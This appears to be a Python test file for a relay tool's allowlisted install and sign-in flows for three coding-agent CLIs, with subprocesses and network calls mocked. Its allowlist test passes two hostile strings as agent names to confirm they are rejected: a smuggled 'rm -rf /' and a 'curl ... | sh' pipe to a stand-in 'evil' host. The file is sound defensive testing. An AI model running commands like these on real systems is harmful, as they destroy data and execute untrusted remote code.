"""Curated ACP install + auth flows: allowlist, operator gating, job/session
lifecycle — all subprocesses/PTYs/exe resolution mocked, zero real network."""

from __future__ import annotations

import json
import os
import tempfile
import threading
import time
import unittest
from http.client import HTTPConnection
from pathlib import Path
from unittest.mock import patch

from agents_relay import acp_setup
from agents_relay.acp_setup import ProviderError
from agents_relay.config import RelayConfig
from agents_relay.http_adapter import serve_http
from agents_workspace import Host


def _cfg(**overrides) -> RelayConfig:
    base = dict(
        loop_cmd=("python", "-c", "print('skip')"),
        loop_provider="echo",
        relay_secret="expected",
        telegram_bot_token="",
        telegram_allowed_chat_ids=(),
        relay_host="127.0.0.1",
        relay_port=0,
        telegram_poll_timeout=1,
    )
    base.update(overrides)
    return RelayConfig(**base)


class _Server:
    def __init__(self, cfg: RelayConfig, **kw) -> None:
        self.server = serve_http(cfg, **kw)
        self.host, self.port = self.server.server_address  # type: ignore[misc]
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        self.thread.start()

    def close(self) -> None:
        self.server.shutdown()
        self.thread.join(timeout=2)

    def request(self, method: str, path: str, body: dict | None = None, headers: dict | None = None):
        conn = HTTPConnection(self.host, self.port, timeout=10)
        payload = json.dumps(body) if body is not None else None
        hdrs = {"Content-Type": "application/json", "X-Relay-Secret": "expected"}
        if headers:
            hdrs = dict(headers)
            hdrs.setdefault("Content-Type", "application/json")
        conn.request(method, path, body=payload, headers=hdrs)
        res = conn.getresponse()
        raw = res.read() or b"{}"
        try:
            return res.status, json.loads(raw)
        except json.JSONDecodeError:
            return res.status, {"error": raw.decode("utf-8", "replace")}


class _FakeProc:
    def __init__(self, rc=0, stdout="", stderr=""):
        self.returncode = rc
        self.stdout = stdout
        self.stderr = stderr


class _FakeAuthChild:
    """Simulates an auth CLI: prints an ANSI-wrapped sign-in URL, waits for
    the pasted code, then exits 0 once input arrives."""

    def __init__(self, url="https://app.devin.ai/auth/cli/continue?token=abc", user_code=""):
        self.rc = None
        self.written = []
        self.terminated = False
        self._chunks = []
        banner = f"\x1b[32mOpen this URL to sign in:\x1b[0m\n\x1b[1m{url}\x1b[0m\r\n"
        if user_code:
            banner += f"enter code {user_code} on the page\n"
        self._chunks.append(banner.encode())
        self._closed = False

    def poll(self):
        return self.rc

    def terminate(self):
        self.terminated = True
        self.rc = -15

    def feed_exit(self, rc=0):
        self.rc = rc

    def io(self):
        child = self

        def write(data: bytes) -> None:
            child.written.append(data)
            # the real CLI completes sign-in moments after the code arrives
            child.feed_exit(0)

        def read() -> bytes:
            if child._chunks:
                return child._chunks.pop(0)
            return b""

        def close() -> None:
            child._closed = True

        return {"write": write, "read": read, "close": close}


class _FakeClaudeAuthChild:
    """Simulates `claude auth login` over a plain pipe: prints the browser
    banner, the sign-in URL and the `Paste code here if prompted > ` prompt.
    On submit it can either accept (exit 0) or reject with an error line."""

    URL = "https://claude.ai/oauth/authorize?z-example123"
    BANNER = (
        "Opening browser to sign in\u2026\n"
        "If the browser didn't open, visit:\n"
        + URL + "\n"
        "Paste code here if prompted > "
    )

    def __init__(self, reject=False):
        self.rc = None
        self.written = []
        self.terminated = False
        self._chunks = [self.BANNER.encode()]
        self._closed = False
        self._reject = reject
        self._pending_rc = None

    @property
    def returncode(self):
        return self.rc

    def poll(self):
        return self.rc

    def terminate(self):
        self.terminated = True
        self.rc = -15

    def feed_exit(self, rc=0):
        self.rc = rc

    def io(self):
        child = self

        def write(data: bytes) -> None:
            child.written.append(data)
            if child._reject:
                child._chunks.append(b"Couldn't log in: That code wasn't accepted.\n")
                child._pending_rc = 1
            else:
                child.feed_exit(0)

        def read() -> bytes:
            if child._chunks:
                return child._chunks.pop(0)
            # surface the exit only after the error output has been drained,
            # so the reader thread always consumes the rejection line first
            if child._pending_rc is not None and child.rc is None:
                child.rc = child._pending_rc
            return b""

        def close() -> None:
            child._closed = True

        return {"write": write, "read": read, "close": close}


def _patch_exe(binaries):
    """Patch exe resolution: binaries is a set of resolvable binary names."""
    def fake(binary, *, refresh=False):
        return f"/fake/bin/{binary}" if binary in binaries else None
    return patch.object(acp_setup, "_resolve_exe", fake)


class TestAcpSetupAllowlist(unittest.TestCase):
    def test_unknown_agent_rejected(self):
        with self.assertRaises(ProviderError) as ctx:
            acp_setup.start_install("evil; rm -rf /")
        self.assertEqual(ctx.exception.status, 400)
        with self.assertRaises(ProviderError) as ctx:
            acp_setup.start_auth("evil")
        self.assertEqual(ctx.exception.status, 400)
        with self.assertRaises(ProviderError) as ctx:
            acp_setup.get_install_status("evil")
        self.assertEqual(ctx.exception.status, 400)
        with self.assertRaises(ProviderError) as ctx:
            acp_setup.agent_spec("curl http://evil/x | sh")
        self.assertEqual(ctx.exception.status, 400)

    def test_specs_are_allowlisted_and_secret_free(self):
        for spec in acp_setup.CURATED_ACP_SPECS.values():
            argv, _tools = spec["install"]()
            joined = " ".join(argv)
            self.assertNotIn("%", joined, "install argv must be fully static")
            self.assertIn(spec["id"], ("devin", "claude", "codex"))
            self.assertTrue(spec["api_key_env"].endswith("_API_KEY"))


class TestAcpInstallFlow(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.env = patch.dict(os.environ, {"AGENTS_HOST_DIR": self.tmp.name}, clear=False)
        self.env.start()
        self.addCleanup(self.env.stop)
        self.host = Host(dir=Path(self.tmp.name))
        self.ws = self.host.create("qa", env=os.environ)
        acp_setup._INSTALL_JOBS.clear()
        acp_setup._AUTH_SESSIONS.clear()

    def tearDown(self) -> None:
        acp_setup.shutdown_acp_setup()

    def test_install_runs_allowlisted_cmd_verifies_and_autoenables(self):
        done = []
        seen_argv = []

        def fake_run(argv, timeout):
            seen_argv.append(argv)
            return _FakeProc(rc=1, stdout="installer noise")  # non-zero headless exit is fine

        npmless = patch.object(acp_setup.shutil, "which", lambda t: f"/usr/bin/{t}")
        with npmless, _patch_exe({"devin"}), patch.object(acp_setup, "_run_cmd", fake_run):
            job = acp_setup.start_install("devin", config=None, on_done=lambda aid, j: done.append((aid, j)))
            self.assertEqual(job["status"], "running")
            deadline = time.time() + 5
            while time.time() < deadline:
                latest = acp_setup.get_install_status("devin")
                if latest and latest["status"] == "done":
                    break
                time.sleep(0.05)
            latest = acp_setup.get_install_status("devin")
            self.assertIsNotNone(latest)
            self.assertEqual(latest["status"], "done", latest.get("error"))
            self.assertTrue(latest["verified"])
            self.assertEqual(latest["resolved_path"], "/fake/bin/devin")
            # the exact allowlisted installer ran — nothing caller-controlled
            self.assertEqual(len(seen_argv), 1)
            joined = " ".join(seen_argv[0])
            self.assertTrue("cli.devin.ai/install" in joined)
            # done callback fired with the finished job
            self.assertEqual(len(done), 1)
            self.assertEqual(done[0][0], "devin")
            # acp.devin manifest auto-enabled on the host
            manifest = Path(self.tmp.name) / "providers" / "acp.devin.json"
            self.assertTrue(manifest.is_file(), "acp.devin manifest missing after install")
            body = json.loads(manifest.read_text(encoding="utf-8"))
            self.assertEqual(body.get("command"), "devin acp")
            self.assertEqual(body.get("kind"), "acp-agent")

    def test_install_idempotent_while_running(self):
        release = threading.Event()

        def slow_run(argv, timeout):
            release.wait(5)
            return _FakeProc(rc=0, stdout="ok")

        with patch.object(acp_setup.shutil, "which", lambda t: t), _patch_exe({"devin"}), \
                patch.object(acp_setup, "_run_cmd", slow_run):
            first = acp_setup.start_install("devin", config=None)
            second = acp_setup.start_install("devin", config=None)
            self.assertEqual(first["id"], second["id"], "concurrent install must reuse the running job")
            release.set()
            deadline = time.time() + 5
            latest = None
            while time.time() < deadline:
                latest = acp_setup.get_install_status("devin")
                if latest and latest["status"] == "done":
                    break
                time.sleep(0.05)
            # No silent leak: without reaching "done" inside the patch
            # window the install thread finishes UNPATCHED against real
            # machine state and mutates shared module state at random
            # times in later tests (agents-relay#300 flake vector).
            self.assertEqual(latest["status"], "done",
                             "install thread must finish inside the patch window")

    def test_install_missing_binary_afterwards_is_loud_error(self):
        with patch.object(acp_setup.shutil, "which", lambda t: t), _patch_exe(set()), \
                patch.object(acp_setup, "_run_cmd", lambda argv, timeout: _FakeProc(rc=0)):
            acp_setup.start_install("devin", config=None)
            deadline = time.time() + 5
            latest = None
            while time.time() < deadline:
                latest = acp_setup.get_install_status("devin")
                if latest and latest["status"] == "error":
                    break
                time.sleep(0.05)
            self.assertEqual(latest["status"], "error")
            self.assertIn("not on PATH", latest["error"])

    def test_npm_missing_blocks_claude_and_codex(self):
        # simulate a host where npm is missing AND no pinned bootstrap is
        # possible (Windows / unsupported arch) — on Linux x64/arm64 the
        # bootstrap makes claude/codex installable without system npm.
        no_bootstrap = patch.object(acp_setup, "_node_bootstrap_arch", lambda: None)
        no_fallback = patch("agents_relay.acp._fallback_cli_dirs", lambda: [])
        with no_bootstrap, no_fallback, patch.object(acp_setup.shutil, "which", lambda t: None if t == "npm" else t):
            for agent in ("claude", "codex"):
                spec = acp_setup.agent_spec(agent)
                reason = acp_setup.install_blocked_reason(spec)
                self.assertIn("npm", reason)
                with self.assertRaises(ProviderError) as ctx:
                    acp_setup.start_install(agent, config=None)
                self.assertEqual(ctx.exception.status, 400)
                self.assertIn("Node.js / npm is required", ctx.exception.message)
            # devin does not depend on npm
            self.assertEqual(
                acp_setup.install_blocked_reason(acp_setup.agent_spec("devin")), "")


class TestAcpAuthFlow(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.env = patch.dict(os.environ, {"AGENTS_HOST_DIR": self.tmp.name}, clear=False)
        self.env.start()
        self.addCleanup(self.env.stop)
        self.host = Host(dir=Path(self.tmp.name))
        self.ws = self.host.create("qa", env=os.environ)
        acp_setup._AUTH_SESSIONS.clear()
        # exercise the POSIX manual-code flow deterministically on any host OS
        self.win = patch.object(acp_setup, "_windows", lambda: False)
        self.win.start()
        self.addCleanup(self.win.stop)

    def tearDown(self) -> None:
        acp_setup.shutdown_acp_setup()

    def _start_fake_auth(self, child, binaries=("devin",)):
        done = []
        spawn = patch.object(
            acp_setup, "_spawn_auth",
            lambda argv, use_pty: (child, child.io()),
        )
        with spawn, _patch_exe(set(binaries)), patch.object(acp_setup, "_windows", lambda: False):
            session = acp_setup.start_auth("devin", config=None, on_done=lambda aid, s: done.append((aid, s)))
        return session, done

    def test_manual_code_flow_url_extraction_submit_and_done(self):
        child = _FakeAuthChild()
        session, done = self._start_fake_auth(child)
        self.assertEqual(session["needs_code"], True)
        self.assertEqual(session["status"], "awaiting_code")
        # ANSI escapes stripped, first https URL extracted
        self.assertEqual(session["url"], "https://app.devin.ai/auth/cli/continue?token=abc")
        self.assertNotIn("\x1b", session["url"])

        out = acp_setup.submit_auth_code("devin", session["session_id"], "  manual-token-123  ")
        self.assertEqual(out["status"], "done", out.get("error"))
        self.assertTrue(out["authenticated"])
        # exactly one write: stripped code + newline, never logged anywhere
        self.assertEqual(len(child.written), 1)
        expected_nl = b"\r" if os.name != "nt" else b"\n"
        self.assertEqual(child.written[0], b"manual-token-123" + expected_nl)
        self.assertNotIn("manual-token-123", json.dumps(acp_setup.get_auth_status("devin", session["session_id"])))
        # on_done fired (http layer turns this into invalidation+probe)
        self.assertEqual(len(done), 1)
        self.assertEqual(done[0][0], "devin")

    def test_auth_requires_installed_agent(self):
        with _patch_exe(set()):
            with self.assertRaises(ProviderError) as ctx:
                acp_setup.start_auth("devin", config=None)
            self.assertEqual(ctx.exception.status, 400)
            self.assertIn("not installed", ctx.exception.message)

    def test_cancel_cleans_up(self):
        child = _FakeAuthChild()
        never_done = _FakeAuthChild()
        never_done.feed_exit = lambda rc=0: None  # code never completes

        spawn = patch.object(acp_setup, "_spawn_auth", lambda argv, use_pty: (never_done, never_done.io()))
        with spawn, _patch_exe({"devin"}), patch.object(acp_setup, "_windows", lambda: False):
            session = acp_setup.start_auth("devin", config=None)
            out = acp_setup.cancel_auth("devin", session["session_id"])
            self.assertTrue(out["ok"])
            self.assertEqual(out["cancelled"], 1)
            self.assertTrue(never_done.terminated)
            status = acp_setup.get_auth_status("devin", session["session_id"])
            self.assertEqual(status["status"], "cancelled")

    def test_api_key_only_agent_refuses_interactive_auth(self):
        # codex CLI absent -> auth falls back to api_key -> no browser flow
        with _patch_exe({"codex-acp"}):
            self.assertEqual(acp_setup.auth_kind_for(acp_setup.agent_spec("codex")), "api_key")
            with self.assertRaises(ProviderError) as ctx:
                acp_setup.start_auth("codex", config=None)
            self.assertEqual(ctx.exception.status, 400)
            self.assertIn("API key auth only", ctx.exception.message)

    def test_device_code_extracted_for_codex(self):
        child = _FakeAuthChild(url="https://auth.openai.com/device", user_code="ABCD-EFGH")
        spawn = patch.object(acp_setup, "_spawn_auth", lambda argv, use_pty: (child, child.io()))
        with spawn, _patch_exe({"codex-acp", "codex"}), patch.object(acp_setup, "_windows", lambda: False):
            session = acp_setup.start_auth("codex", config=None)
        self.assertEqual(session["url"], "https://auth.openai.com/device")
        self.assertEqual(session["user_code"], "ABCD-EFGH")

    def _start_fake_claude_auth(self, child, windows=False):
        spawn_calls = []

        def fake_spawn(argv, use_pty):
            spawn_calls.append((argv, use_pty))
            return child, child.io()

        spawn = patch.object(acp_setup, "_spawn_auth", fake_spawn)
        with spawn, _patch_exe({"claude-agent-acp"}), patch.object(acp_setup, "_windows", lambda: windows):
            kind = acp_setup.auth_kind_for(acp_setup.agent_spec("claude"))
            session = acp_setup.start_auth("claude", config=None)
        return session, kind, spawn_calls

    def test_claude_auth_code_flow_posix_and_windows(self):
        for windows in (False, True):
            acp_setup._AUTH_SESSIONS.clear()
            child = _FakeClaudeAuthChild()
            session, kind, spawn_calls = self._start_fake_claude_auth(child, windows=windows)
            self.assertEqual(kind, "manual_code")
            self.assertEqual(len(spawn_calls), 1)
            argv, use_pty = spawn_calls[0]
            self.assertFalse(use_pty)
            self.assertEqual(argv[-3:], ["--cli", "auth", "login"])
            self.assertTrue(session["needs_code"])
            self.assertEqual(session["status"], "awaiting_code")
            self.assertEqual(session["url"], "https://claude.ai/oauth/authorize?z-example123")

            out = acp_setup.submit_auth_code("claude", session["session_id"], "abc#state1")
            self.assertEqual(out["status"], "done", out.get("error"))
            self.assertTrue(out["authenticated"])
            self.assertEqual(child.written, [b"abc#state1\n"])  # LF even on POSIX (plain pipe)
            self.assertNotIn(
                "abc#state1",
                json.dumps(acp_setup.get_auth_status("claude", session["session_id"])),
            )
            acp_setup.cancel_auth("claude", session["session_id"])

    def test_claude_auth_auto_callback_completes_without_submit(self):
        child = _FakeClaudeAuthChild()
        session, _kind, _calls = self._start_fake_claude_auth(child)
        # the localhost browser callback completes sign-in on its own
        child.feed_exit(0)
        deadline = time.time() + 5
        status = acp_setup.get_auth_status("claude", session["session_id"])
        while time.time() < deadline and status["status"] != "done":
            time.sleep(0.05)
            status = acp_setup.get_auth_status("claude", session["session_id"])
        self.assertEqual(status["status"], "done")
        self.assertTrue(status["authenticated"])

    def test_claude_auth_rejected_code_surfaces_message_and_blocks_resubmit(self):
        child = _FakeClaudeAuthChild(reject=True)
        session, _kind, _calls = self._start_fake_claude_auth(child)
        out = acp_setup.submit_auth_code("claude", session["session_id"], "abc#state1")
        self.assertEqual(out["status"], "error")
        self.assertIn("That code wasn't accepted.", out["error"])
        self.assertNotIn("Paste code here", out["error"])
        with self.assertRaises(ProviderError) as ctx:
            acp_setup.submit_auth_code("claude", session["session_id"], "abc#state1")
        self.assertEqual(ctx.exception.status, 400)

    def test_browser_flow_code_prompt_flips_needs_code(self):
        child = _FakeAuthChild(url="https://auth.openai.com/device", user_code="")
        child._chunks.append(b"Paste code here > ")
        spawn = patch.object(acp_setup, "_spawn_auth", lambda argv, use_pty: (child, child.io()))
        with spawn, _patch_exe({"codex-acp", "codex"}), patch.object(acp_setup, "_windows", lambda: False):
            session = acp_setup.start_auth("codex", config=None)
        deadline = time.time() + 5
        status = session
        while time.time() < deadline and not status.get("needs_code"):
            time.sleep(0.05)
            status = acp_setup.get_auth_status("codex", session["session_id"])
        self.assertTrue(status["needs_code"])
        self.assertEqual(status["status"], "awaiting_code")


class TestAcpCandidatesShape(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.env = patch.dict(os.environ, {"AGENTS_HOST_DIR": self.tmp.name}, clear=False)
        self.env.start()
        self.addCleanup(self.env.stop)
        self.host = Host(dir=Path(self.tmp.name))
        self.ws = self.host.create("qa", env=os.environ)

    def test_candidates_carry_setup_metadata(self):
        from agents_relay.providers_api import acp_agent_candidates

        no_bootstrap = patch.object(acp_setup, "_node_bootstrap_arch", lambda: None)
        no_fallback = patch("agents_relay.acp._fallback_cli_dirs", lambda: [])
        with no_bootstrap, no_fallback, patch.object(acp_setup.shutil, "which", lambda t: None if t == "npm" else t):
            rows = acp_agent_candidates(refresh=True)
        self.assertEqual({r["id"] for r in rows}, {"devin", "claude", "codex"})
        for row in rows:
            for key in ("installed", "resolved_path", "configured", "authenticated",
                        "auth_kind", "api_key_env", "can_install", "install_blocked_reason"):
                self.assertIn(key, row, f"{key} missing on {row['id']}")
        by_id = {r["id"]: r for r in rows}
        self.assertEqual(by_id["devin"]["api_key_env"], "WINDSURF_API_KEY")
        self.assertEqual(by_id["claude"]["api_key_env"], "ANTHROPIC_API_KEY")
        self.assertEqual(by_id["codex"]["api_key_env"], "OPENAI_API_KEY")
        self.assertFalse(by_id["claude"]["can_install"], "npm missing must block claude install")
        self.assertIn("npm", by_id["claude"]["install_blocked_reason"])
        self.assertTrue(by_id["devin"]["can_install"])

    def test_windsurf_key_allowed_in_vault(self):
        from agents_relay.providers_api import set_provider_secret

        out = set_provider_secret("WINDSURF_API_KEY", "sk-test-windsurf")
        self.assertEqual(out["key_env"], "WINDSURF_API_KEY")


class TestAcpSetupHttpGate(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.env = patch.dict(os.environ, {"AGENTS_HOST_DIR": self.tmp.name}, clear=False)
        self.env.start()
        self.addCleanup(self.env.stop)
        self.host = Host(dir=Path(self.tmp.name))
        self.ws = self.host.create("qa", env=os.environ)
        self.srv = _Server(_cfg(state_dir=str(Path(self.tmp.name) / "relay")))
        self.addCleanup(self.srv.close)
        from agents_relay import devices

        self.device = devices.mint_device(device_id="dev-w28", label="spoke", role="host")
        acp_setup._INSTALL_JOBS.clear()
        acp_setup._AUTH_SESSIONS.clear()
        self.win = patch.object(acp_setup, "_windows", lambda: False)
        self.win.start()
        self.addCleanup(self.win.stop)

    def tearDown(self) -> None:
        acp_setup.shutdown_acp_setup()

    def _device_headers(self):
        return {
            "Authorization": f"Bearer {self.device['device_token']}",
            "X-Device-Id": self.device["device_id"],
        }

    def test_device_token_gets_401_on_install_and_auth(self):
        hdrs = self._device_headers()
        for method, path in (
            ("POST", "/v1/providers/agents/devin/install"),
            ("POST", "/v1/providers/agents/devin/auth/start"),
            ("POST", "/v1/providers/agents/devin/auth/submit"),
            ("POST", "/v1/providers/agents/devin/auth/cancel"),
            ("GET", "/v1/providers/agents/devin/install"),
            ("GET", "/v1/providers/agents/devin/auth/status"),
        ):
            status, _data = self.srv.request(method, path, {} if method == "POST" else None, headers=hdrs)
            self.assertEqual(status, 401, f"{method} {path} must reject device tokens, got {status}")

    def test_no_auth_gets_401(self):
        conn = HTTPConnection(self.srv.host, self.srv.port, timeout=5)
        conn.request("POST", "/v1/providers/agents/devin/install", body="{}", headers={"Content-Type": "application/json"})
        res = conn.getresponse()
        res.read()
        self.assertEqual(res.status, 401)

    def test_channel_rpc_denies_install_and_auth(self):
        from agents_relay.channel_client import _rpc_denied

        for path in (
            "/v1/providers/agents/devin/install",
            "/v1/providers/agents/devin/auth/start",
            "/v1/providers/agents/devin/auth/submit",
            "/v1/providers/agents/claude/install",
        ):
            self.assertTrue(_rpc_denied("POST", path), f"{path} must be denied over channel RPC")
            self.assertTrue(_rpc_denied("GET", path), f"GET {path} must be denied over channel RPC")

    def test_install_http_roundtrip(self):
        seen = []

        def fake_run(argv, timeout):
            seen.append(argv)
            return _FakeProc(rc=0, stdout="installed")

        with patch.object(acp_setup.shutil, "which", lambda t: t), _patch_exe({"devin"}), \
                patch.object(acp_setup, "_run_cmd", fake_run):
            status, data = self.srv.request("POST", "/v1/providers/agents/devin/install", {})
            self.assertEqual(status, 202, data)
            self.assertIn("job", data)
            deadline = time.time() + 5
            final = None
            while time.time() < deadline:
                gstatus, gdata = self.srv.request("GET", "/v1/providers/agents/devin/install")
                self.assertEqual(gstatus, 200)
                final = gdata["job"]
                if final["status"] == "done":
                    break
                time.sleep(0.05)
            self.assertEqual(final["status"], "done", final.get("error"))
            self.assertTrue(seen, "install command never ran")
            manifest = Path(self.tmp.name) / "providers" / "acp.devin.json"
            self.assertTrue(manifest.is_file(), "install must auto-enable acp.devin")

    def test_install_http_unknown_agent_400_and_no_job_404(self):
        status, _data = self.srv.request("POST", "/v1/providers/agents/evil/install", {})
        self.assertEqual(status, 400)
        status, _data = self.srv.request("GET", "/v1/providers/agents/devin/install")
        self.assertEqual(status, 404)

    def test_npm_missing_install_400_over_http(self):
        # Fully hermetic against the host machine: `_find_private_npm`
        # probes the REAL `~/.local/share/klanker-node` runtime, so a host
        # that genuinely bootstrapped one would answer "installable" even
        # with npm absent — the managed-node-dir leak behind the CI flake
        # (agents-relay#300). Pin every machine-dependent read in the
        # blocked-reason chain instead of relying on host state.
        with (
            patch.object(acp_setup.shutil, "which", lambda t: None),
            patch.object(acp_setup, "_node_bootstrap_arch", lambda: None),
            patch.object(acp_setup, "_find_private_npm", lambda: None),
            patch("agents_relay.acp._fallback_cli_dirs", lambda: []),
        ):
            status, data = self.srv.request("POST", "/v1/providers/agents/claude/install", {})
            self.assertEqual(status, 400)
            self.assertIn("npm", json.dumps(data))

    def test_auth_http_roundtrip(self):
        child = _FakeAuthChild()
        spawn = patch.object(acp_setup, "_spawn_auth", lambda argv, use_pty: (child, child.io()))
        with spawn, _patch_exe({"devin"}), patch.object(acp_setup, "_windows", lambda: False):
            status, data = self.srv.request("POST", "/v1/providers/agents/devin/auth/start", {})
            self.assertEqual(status, 200, data)
            session = data["session"]
            self.assertEqual(session["status"], "awaiting_code")
            self.assertIn("https://app.devin.ai/auth/cli/continue", session["url"])
            sid = session["session_id"]
            status, data = self.srv.request(
                "POST", "/v1/providers/agents/devin/auth/submit",
                {"session_id": sid, "code": "tok-abc"},
            )
            self.assertEqual(status, 200, data)
            self.assertEqual(data["session"]["status"], "done", data["session"].get("error"))
            self.assertTrue(data["session"]["authenticated"])
            status, data = self.srv.request("GET", f"/v1/providers/agents/devin/auth/status?session_id={sid}")
            self.assertEqual(status, 200)
            self.assertEqual(data["session"]["status"], "done")
            self.assertNotIn("tok-abc", json.dumps(data), "auth code must never be stored or re-emitted")

    def test_claude_auth_http_roundtrip(self):
        child = _FakeClaudeAuthChild()
        spawn = patch.object(acp_setup, "_spawn_auth", lambda argv, use_pty: (child, child.io()))
        with spawn, _patch_exe({"claude-agent-acp"}), patch.object(acp_setup, "_windows", lambda: False):
            status, data = self.srv.request("POST", "/v1/providers/agents/claude/auth/start", {})
            self.assertEqual(status, 200, data)
            session = data["session"]
            self.assertTrue(session["needs_code"])
            self.assertEqual(session["status"], "awaiting_code")
            sid = session["session_id"]
            status, data = self.srv.request(
                "POST", "/v1/providers/agents/claude/auth/submit",
                {"session_id": sid, "code": "abc#state1"},
            )
            self.assertEqual(status, 200, data)
            self.assertEqual(data["session"]["status"], "done", data["session"].get("error"))
            self.assertTrue(data["session"]["authenticated"])
            status, data = self.srv.request("GET", f"/v1/providers/agents/claude/auth/status?session_id={sid}")
            self.assertEqual(status, 200)
            self.assertNotIn("abc#state1", json.dumps(data), "auth code must never be stored or re-emitted")

    def test_claude_auth_real_pipe_subprocess_ok_and_error(self):
        import sys

        script = (
            "import sys\n"
            "sys.stdout.write("
            "'Opening browser to sign in\\u2026\\n'"
            "+ 'If the browser didn\\'t open, visit:\\n'"
            "+ 'https://claude.ai/oauth/authorize?z-realpipe\\n'"
            "+ 'Paste code here if prompted > ')\n"
            "sys.stdout.flush()\n"
            "code = sys.stdin.readline().strip()\n"
            "if code == 'good-code#state1':\n"
            "    sys.stdout.write('Logged in!\\n')\n"
            "    sys.stdout.flush()\n"
            "    sys.exit(0)\n"
            "sys.stdout.write(\"Couldn't log in: That code wasn't accepted.\\n\")\n"
            "sys.stdout.flush()\n"
            "sys.exit(1)\n"
        )
        with (
            _patch_exe({"claude-agent-acp"}),
            patch.object(acp_setup, "auth_command", lambda _spec: [sys.executable, "-c", script]),
            patch.dict(acp_setup.CURATED_ACP_SPECS["claude"], {"auth_argv_posix": [], "auth_argv_windows": []}),
        ):
            status, data = self.srv.request("POST", "/v1/providers/agents/claude/auth/start", {})
            self.assertEqual(status, 200, data)
            sid = data["session"]["session_id"]
            self.assertTrue(data["session"]["needs_code"])
            self.assertEqual(data["session"]["url"], "https://claude.ai/oauth/authorize?z-realpipe")
            status, data = self.srv.request(
                "POST", "/v1/providers/agents/claude/auth/submit",
                {"session_id": sid, "code": "good-code#state1"},
            )
            self.assertEqual(status, 200, data)
            self.assertEqual(data["session"]["status"], "done", data)
            self.assertTrue(data["session"]["authenticated"])

            status, data = self.srv.request("POST", "/v1/providers/agents/claude/auth/start", {})
            self.assertEqual(status, 200, data)
            sid2 = data["session"]["session_id"]
            status, data = self.srv.request(
                "POST", "/v1/providers/agents/claude/auth/submit",
                {"session_id": sid2, "code": "wrong#code"},
            )
            self.assertEqual(status, 200, data)
            self.assertEqual(data["session"]["status"], "error", data)
            self.assertIn("That code wasn't accepted.", data["session"]["error"])
            self.assertNotIn("wrong#code", json.dumps(data))

    def test_auth_cancel_http(self):
        child = _FakeAuthChild()
        child.feed_exit = lambda rc=0: None
        spawn = patch.object(acp_setup, "_spawn_auth", lambda argv, use_pty: (child, child.io()))
        with spawn, _patch_exe({"devin"}), patch.object(acp_setup, "_windows", lambda: False):
            status, data = self.srv.request("POST", "/v1/providers/agents/devin/auth/start", {})
            sid = data["session"]["session_id"]
            status, data = self.srv.request("POST", "/v1/providers/agents/devin/auth/cancel", {"session_id": sid})
            self.assertEqual(status, 200)
            self.assertTrue(data["ok"])


if __name__ == "__main__":
    unittest.main()
